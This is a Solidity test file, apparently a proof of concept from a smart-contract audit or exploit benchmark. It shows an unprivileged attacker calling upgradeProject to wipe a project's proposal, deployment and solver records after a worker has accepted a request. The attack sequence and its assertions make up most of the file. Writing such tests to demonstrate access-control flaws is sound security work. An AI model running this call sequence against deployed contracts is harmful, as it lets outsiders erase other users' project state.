// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_90_L05_r1 is ExhibitHarness {
    bytes32 projId;
    bytes32 reqID;
    address builder = vm.addr(0x1234);
    address attacker = vm.addr(0xBAD);

    function _setupProject() internal {
        vm.startPrank(builder);
        blueprint.createProjectIDAndProposalRequest(projId, "base64RecParam", "https://server.example.com");
        reqID = blueprint.createProjectIDAndDeploymentRequest(projId, "base64Proposal", "https://server.example.com");
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        projId = projectId;

        // 1. Builder creates a project with proposal + deployment request
        _setupProject();

        // 2. Normal operation: a worker accepts the deployment request
        vm.prank(workerAddress);
        bool okBefore = blueprint.submitDeploymentRequest(projId, reqID);
        assertTrue(okBefore, "worker acceptance failed before attack");

        // project info is populated before the attack
        (address solverBefore, bytes32 propBefore, bytes32[] memory depsBefore) = blueprint.getProjectInfo(projId);
        assertTrue(propBefore != 0, "proposal id missing before attack");
        assertTrue(depsBefore.length == 1, "deployment id list missing before attack");
        assertEq(solverBefore, dummyAddress, "solver addr unexpected before attack");

        // 3. Attacker (unprivileged) resets the project via upgradeProject
        _attacker(attacker);
        bytes memory data = abi.encodeCall(blueprint.upgradeProject, (projId));
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject not callable by attacker");

        // 4. Assert harm: project identifiers wiped by the attacker
        (address solverAfter, bytes32 propAfter, bytes32[] memory depsAfter) = blueprint.getProjectInfo(projId);
        assertTrue(propAfter == 0, "proposal requestID not reset by attacker");
        assertTrue(depsAfter.length == 0, "deployment requestID list not reset by attacker");
        assertTrue(solverAfter == dummyAddress, "proposedSolverAddr not reset by attacker");

        // The on-chain request still exists (worker holds it), but the project no
        // longer references it: on-chain state and off-chain/backend records diverge.
        (uint8 status, address waddr) = blueprint.requestDeploymentStatus(reqID);
        assertTrue(status == 2 && waddr == workerAddress, "request status unexpected");
    }
}
